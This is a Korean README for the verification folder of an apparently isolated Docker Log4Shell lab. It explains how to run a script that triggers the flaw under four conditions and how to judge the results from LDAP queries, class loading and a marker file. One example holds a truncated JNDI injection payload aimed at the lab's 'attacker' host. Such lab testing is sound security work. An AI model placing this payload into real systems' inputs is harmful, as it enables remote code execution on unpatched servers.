# verify/ — 지표 수집·결과 (담당 C)

attacker 컨테이너가 compose에 연동된 뒤, 조건①②③④ 각각의 Log4Shell 트리거 결과를
자동으로 수집·기록하기 위한 스크립트와 결과 로그 모음입니다.

## 사전 조건
- `docker compose up -d` 로 victim-v1/v2/v3 + attacker 가 전부 Up 상태
- attacker 호스트명이 `attacker`, 네트워크가 `log4shell-lab_labnet` 인지 확인
  (`docker compose ps`, `docker network ls` 로 확인)

## 사용법
저장소 루트(docker-compose.yml과 같은 위치)에서 실행합니다.

```powershell
# 조건 1~4 전부 순서대로 자동 검증
.\verify\run-check.ps1 -All

# 조건 하나만
.\verify\run-check.ps1 -Condition 1

# 조건③(로컬 가젯 체인)은 팀원 B가 공유한 페이로드가 따로 필요합니다
.\verify\run-check.ps1 -Condition 3 -LocalGadgetPayload '${jndi:ldap://attacker:1389/...}'
```

## 판정 기준 (docs/victim-handoff.md §9와 동일)
1. **JNDI/LDAP 질의 발생** — attacker 로그에 `Received LDAP Query` 존재 여부
2. **원격/로컬 클래스 로딩 성공** — attacker 로그에 `New HTTP Request` + `Response Code: 200` 존재 여부
3. **코드 실행 성공** — victim 컨테이너 안 `/tmp/success` 파일 생성 여부
4. **패치 전후 차이** — 조건④에서는 1)번(LDAP 질의)이 아예 발생하지 않아야 정상

## 결과 기록
- 매 실행 로그는 `results/cond<N>-<timestamp>.log` 로 자동 저장됩니다.
- 모든 조건 실행이 끝나면 `RESULTS.md`의 표를 채워 최종 매트릭스로 정리합니다.
  (로그를 다시 읽고 LDAP 질의/로딩/마커 여부를 O/X로 옮겨 적으면 됩니다)
